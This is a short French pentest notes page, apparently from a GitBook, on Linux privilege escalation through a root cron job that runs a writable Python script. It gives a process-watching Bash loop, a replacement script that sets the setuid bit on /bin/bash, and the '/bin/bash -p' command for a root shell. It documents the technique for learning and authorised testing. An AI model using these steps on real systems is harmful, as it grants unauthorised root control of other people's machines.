---
icon: clock
---

# Tâches cron - script modifié (Python) - Élévation de privilèges Linux

Nous créons un script Bash pour analyser les processus en cours et détecter les tâches cron exécutées sur la machine cible :

```bash
#!/bin/bash

old_process=$(ps -eo user,command)

while true; do
	new_process=$(ps -eo user,command)
	diff <(echo "$old_process") <(echo "$new_process") | grep "[\>\<]" | grep -vE "script|command|kworker"
	old_process=$new_process
done
```

En exécutant ce script, nous remarquons que l'utilisateur **root** est en train d'exécuter un script Python situé dans le répertoire `/opt/tmp.py`.

<figure><img src="../../.gitbook/assets/image (914).png" alt=""><figcaption></figcaption></figure>

Nous avons la possibilité de modifier ce script Python.

<figure><img src="../../.gitbook/assets/image (915).png" alt=""><figcaption></figcaption></figure>

Nous le modifions pour ajouter la commande permettant de définir un **setuid** sur le binaire `/bin/bash`, ce qui nous permettra d'exécuter un shell Bash avec les privilèges de **root** :

```python
#!/usr/bin/env python
import os
import sys
try:
     os.system('chmod u+s /bin/bash')
except:
     sys.exit()
```

Après avoir modifié le script, nous attendons environ une minute pour que la tâche cron s'exécute.

Une fois la tâche cron exécutée, nous pouvons obtenir un shell Bash avec les privilèges **root** en exécutant la commande suivante :

```bash
/bin/bash -p
```

<figure><img src="../../.gitbook/assets/image (916).png" alt=""><figcaption></figcaption></figure>
